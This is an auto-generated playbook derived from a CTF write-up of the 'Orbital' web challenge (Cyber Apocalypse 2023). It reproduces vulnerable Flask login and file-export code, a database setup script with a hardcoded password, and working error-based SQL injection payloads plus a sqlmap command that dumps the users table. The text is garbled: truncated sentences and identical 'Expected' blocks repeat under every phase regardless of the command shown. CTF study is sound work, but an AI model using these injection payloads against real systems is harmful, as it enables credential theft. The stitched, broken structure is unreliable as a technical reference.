# Orbital

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1CEE49CDCF67576E`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Web/Orbital/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Orbital/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Orbital and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

sqlmap, curl, file, docker

## Phases

### enumeration: Enumeration

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Ahh nope. Let's read the source code! In entrypoint.sh, we can see the MySQL database schema: After looking around at the source code, I immediately found a vulnerability in the implementation of JWT (JSON Web Token) in application/util.py: As you can see, the verifyJWT() function is using jwt.decode() method instead of jwt.verify()!!! Wh

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Orbital)-[2023.03.18|22:52:45(HKT)]
└> file web_orbital.zip
web_orbital.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Orbital)-[2023.03.18|22:52:46(HKT)]
└> unzip web_orbital.zip
Archive:  web_orbital.zip
   creating: web_orbital/
   creating: web_orbital/config/
  inflating: web_orbital/config/supervisord.conf
  inflating: web_orbital/Dockerfile
  inflating: web_orbital/build-docker.sh
 extracting: web_orbital/flag.txt
   creating: web_orbital/files/
  inflating: web_orbital/files/communication.mp3
   creating: web_orbital/challenge/
  inflating: web_orbital/challenge/run.py
   creating: web_orbital/challenge/application/
   creating: web_orbital/challenge/application/blueprints/
  inflating: web_orbital/challenge/application/blueprints/routes.py
  inflating: web_orbital/challenge/application/config.py
  inflating: web_orbital/challenge/application/util.py
  inflating: web_orbital/challenge/application/database.py
   creating: web_orbital/challenge/application/static/
   creating: web_orbital/challenge/application/static/css/
  inflating: web_orbital/challenge/application/static/css/bootstrap.min.css
  inflating: web_orbital/challenge/application/static/css/star.css
  inflating: web_orbital/challenge/application/static/css/style.css
  inflating: web_orbital/challenge/application/static/css/graph.css
   creating: web_orbital/challenge/application/static/images/
  inflating: web_orbital/challenge/application/static/images/map.png
  inflating: web_orbital/challenge/application/static/images/logo.png
   creating: web_orbital/challenge/application/static/js/
  inflating: web_orbital/challenge/application/static/js/script.js
  inflating: web_orbital/challenge/application/static/js/dashboard.js
  inflating: web_orbital/challenge/application/static/js/jquery.js
   creating: web_orbital/challenge/application/templates/
  inflating: web_orbital/challenge/application/templates/home.html
  inflating: web_orbital/challenge/application/templates/login.html
  inflating: web_orbital/challenge/application/main.py
  inflating: web_orbital/entrypoint.sh
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect, send_file
from application.database import login, getCommunication
from application.util import response, isAuthenticated
[...]
@api.route('/login', methods=['POST'])
def apiLogin():
    if not request.is_json:
        return response('Invalid JSON!'), 400
    
    data = request.get_json()
    username = data.get('username', '')
    password = <REDACTED_SECRET>'password', '')
    
    if not username or not password:
        <REDACTED_SECRET> response('All fields are required!'), 401
    
    user = login(username, password)
    
    if user:
        session['auth'] = user
        return response('Success'), 200
        
    return response('Invalid credentials!'), 403
...
from colorama import Cursor
from application.util import createJWT, passwordVerify
from flask_mysqldb import MySQL
[...]
def login(username, password):
    # I don't think it's not possible to bypass login because I'm verifying the password later.
    user = query(f'SELECT username, password FROM users WHERE username = "{username}"', one=True)

    if user:
        passwordCheck = passwordVerify(user['password'], password)

        if pass

### enumeration: Enumeration (command 2)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Ahh nope. Let's read the source code! In entrypoint.sh, we can see the MySQL database schema: After looking around at the source code, I immediately found a vulnerability in the implementation of JWT (JSON Web Token) in application/util.py: As you can see, the verifyJWT() function is using jwt.decode() method instead of jwt.verify()!!! Wh

```bash
mysql -u root << EOF
CREATE DATABASE orbital;
CREATE TABLE orbital.users (
    id INTEGER PRIMARY KEY AUTO_INCREMENT,
    username varchar(255) NOT NULL UNIQUE,
    password varchar(255) NOT NULL
);
CREATE TABLE orbital.communication (
    id INTEGER PRIMARY KEY AUTO_INCREMENT,
    source varchar(255) NOT NULL,
    destination varchar(255) NOT NULL,
    name varchar(255) NOT NULL,
    downloadable varchar(255) NOT NULL
);
INSERT INTO orbital.users (username, password) VALUES ('admin', '$(genPass)');
INSERT INTO orbital.communication (source, destination, name, downloadable) VALUES ('Titan', 'Arcturus', 'Ice World Calling Red Giant', 'communication.mp3');
INSERT INTO orbital.communication (source, destination, name, downloadable) VALUES ('Andromeda', 'Vega', 'Spiral Arm Salutations', 'communication.mp3');
INSERT INTO orbital.communication (source, destination, name, downloadable) VALUES ('Proxima Centauri', 'Trappist-1', 'Lone Star Linkup', 'communication.mp3');
INSERT INTO orbital.communication (source, destination, name, downloadable) VALUES ('TRAPPIST-1h', 'Kepler-438b', 'Small World Symposium', 'communication.mp3');
INSERT INTO orbital.communication (source, destination, name, downloadable) VALUES ('Winky', 'Boop', 'Jelly World Japes', 'communication.mp3');
CREATE USER 'user'@'localhost' IDENTIFIED BY 'M@k3l@R!d3s$';
GRANT SELECT ON orbital.users TO 'user'@'localhost';
GRANT SELECT ON orbital.communication TO 'user'@'localhost';
FLUSH PRIVILEGES;
EOF
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect, send_file
from application.database import login, getCommunication
from application.util import response, isAuthenticated
[...]
@api.route('/login', methods=['POST'])
def apiLogin():
    if not request.is_json:
        return response('Invalid JSON!'), 400
    
    data = request.get_json()
    username = data.get('username', '')
    password = <REDACTED_SECRET>'password', '')
    
    if not username or not password:
        <REDACTED_SECRET> response('All fields are required!'), 401
    
    user = login(username, password)
    
    if user:
        session['auth'] = user
        return response('Success'), 200
        
    return response('Invalid credentials!'), 403
...
from colorama import Cursor
from application.util import createJWT, passwordVerify
from flask_mysqldb import MySQL
[...]
def login(username, password):
    # I don't think it's not possible to bypass login because I'm verifying the password later.
    user = query(f'SELECT username, password FROM users WHERE username = "{username}"', one=True)

    if user:
        passwordCheck = passwordVerify(user['password'], password)

        if pass

### enumeration: Enumeration (command 3)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Ahh nope. Let's read the source code! In entrypoint.sh, we can see the MySQL database schema: After looking around at the source code, I immediately found a vulnerability in the implementation of JWT (JSON Web Token) in application/util.py: As you can see, the verifyJWT() function is using jwt.decode() method instead of jwt.verify()!!! Wh

```py
def verifyJWT(token):
    try:
        token_decode = jwt.decode(
            token,
            key,
            algorithms='HS256'
        )

        return token_decode
    except:
        return abort(400, 'Invalid token!')
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect, send_file
from application.database import login, getCommunication
from application.util import response, isAuthenticated
[...]
@api.route('/login', methods=['POST'])
def apiLogin():
    if not request.is_json:
        return response('Invalid JSON!'), 400
    
    data = request.get_json()
    username = data.get('username', '')
    password = <REDACTED_SECRET>'password', '')
    
    if not username or not password:
        <REDACTED_SECRET> response('All fields are required!'), 401
    
    user = login(username, password)
    
    if user:
        session['auth'] = user
        return response('Success'), 200
        
    return response('Invalid credentials!'), 403
...
from colorama import Cursor
from application.util import createJWT, passwordVerify
from flask_mysqldb import MySQL
[...]
def login(username, password):
    # I don't think it's not possible to bypass login because I'm verifying the password later.
    user = query(f'SELECT username, password FROM users WHERE username = "{username}"', one=True)

    if user:
        passwordCheck = passwordVerify(user['password'], password)

        if pass

### exploitation: Exploitation

In /api/login route, we found that the login SQL query doesn't use prepare statement. Armed with above information, instead of doing authentication bypass, we can try to exfiltrate data from the database via SQL injection. To do so, I'll try to trigger an error: Oh!! We've triggered an SQL syntax error! Let's try to supply 2 double quotes: No error!! Which means the login api is vulnerable to Error-based MySQL injection!! Then, according to PayloadsAllTheThings, we can use UpdateXML function to

Documented artifact:
{
    "username":"\"",
    "password":"test"
}

**Expected:** {"username":"\"AND updatexml(rand(),concat(CHAR(126),version(),CHAR(126)),null)-\"","password":"test"}
...
{"username":"\"AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),username,0x3a,password,CHAR(126)) FROM users LIMIT 0,1)),null)-\"","password":"test"}
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Orbital)-[2023.03.19|12:46:17(HKT)]
└> sqlmap -u http://{target_ip}:30809/api/login --data='{"username":"test","password":"test"}' --dbms=MySQL --batch -D orbital -T users --dump
[..]
JSON data found in POST body. Do you want to process it? [Y/n/q] Y
[12:46:35] [INFO] testing connection to the target URL
[12:46:36] [WARNING] the web server responded with an HTTP error code (403) which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: JSON username ((custom) POST)
    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: {"username":"test"="test" AND (SELECT 2688 FROM(SELECT COUNT(*),CONCAT(0x71716b7171,(SELECT (ELT(2688=2688,1))),0x7176786b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND "test"=

### exploitation: Exploitation (command 2)

In /api/login route, we found that the login SQL query doesn't use prepare statement. Armed with above information, instead of doing authentication bypass, we can try to exfiltrate data from the database via SQL injection. To do so, I'll try to trigger an error: Oh!! We've triggered an SQL syntax error! Let's try to supply 2 double quotes: No error!! Which means the login api is vulnerable to Error-based MySQL injection!! Then, according to PayloadsAllTheThings, we can use UpdateXML function to

Documented artifact:
AND updatexml(rand(),concat(CHAR(126),version(),CHAR(126)),null)-
AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),schema_name,CHAR(126)) FROM information_schema.schemata LIMIT data_offset,1)),null)--
AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),TABLE_NAME,CHAR(126)) FROM information_schema.TABLES WHERE table_schema=data_column LIMIT data_offset,1)),null)--
AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),column_name,CHAR(126)) FROM information_schema.columns WHERE TABLE_NAME=data_table LIMIT data_offset,1)),null)--
AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),data_info,CHAR(126)) FROM data_table.data_column LIMIT data_offset,1)),null)--

**Expected:** {"username":"\"AND updatexml(rand(),concat(CHAR(126),version(),CHAR(126)),null)-\"","password":"test"}
...
{"username":"\"AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),username,0x3a,password,CHAR(126)) FROM users LIMIT 0,1)),null)-\"","password":"test"}
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Orbital)-[2023.03.19|12:46:17(HKT)]
└> sqlmap -u http://{target_ip}:30809/api/login --data='{"username":"test","password":"test"}' --dbms=MySQL --batch -D orbital -T users --dump
[..]
JSON data found in POST body. Do you want to process it? [Y/n/q] Y
[12:46:35] [INFO] testing connection to the target URL
[12:46:36] [WARNING] the web server responded with an HTTP error code (403) which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: JSON username ((custom) POST)
    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: {"username":"test"="test" AND (SELECT 2688 FROM(SELECT COUNT(*),CONCAT(0x71716b7171,(SELECT (ELT(2688=2688,1))),0x7176786b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND "test"=

### exploitation: Exploitation (command 3)

In /api/login route, we found that the login SQL query doesn't use prepare statement. Armed with above information, instead of doing authentication bypass, we can try to exfiltrate data from the database via SQL injection. To do so, I'll try to trigger an error: Oh!! We've triggered an SQL syntax error! Let's try to supply 2 double quotes: No error!! Which means the login api is vulnerable to Error-based MySQL injection!! Then, according to PayloadsAllTheThings, we can use UpdateXML function to

```py
@api.route('/export', methods=['POST'])
@isAuthenticated
def exportFile():
    if not request.is_json:
        return response('Invalid JSON!'), 400
    
    data = request.get_json()
    communicationName = data.get('name', '')

    try:
        # Everyone is saying I should escape specific characters in the filename. I don't know why.
        return send_file(f'/communications/{communicationName}', as_attachment=True)
    except:
        return response('Unable to retrieve the communication'), 400
```

**Expected:** {"username":"\"AND updatexml(rand(),concat(CHAR(126),version(),CHAR(126)),null)-\"","password":"test"}
...
{"username":"\"AND updatexml(rand(),concat(0x3a,(SELECT concat(CHAR(126),username,0x3a,password,CHAR(126)) FROM users LIMIT 0,1)),null)-\"","password":"test"}
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Orbital)-[2023.03.19|12:46:17(HKT)]
└> sqlmap -u http://{target_ip}:30809/api/login --data='{"username":"test","password":"test"}' --dbms=MySQL --batch -D orbital -T users --dump
[..]
JSON data found in POST body. Do you want to process it? [Y/n/q] Y
[12:46:35] [INFO] testing connection to the target URL
[12:46:36] [WARNING] the web server responded with an HTTP error code (403) which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: JSON username ((custom) POST)
    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: {"username":"test"="test" AND (SELECT 2688 FROM(SELECT COUNT(*),CONCAT(0x71716b7171,(SELECT (ELT(2688=2688,1))),0x7176786b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND "test"=

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Web/Orbital/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Orbital/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
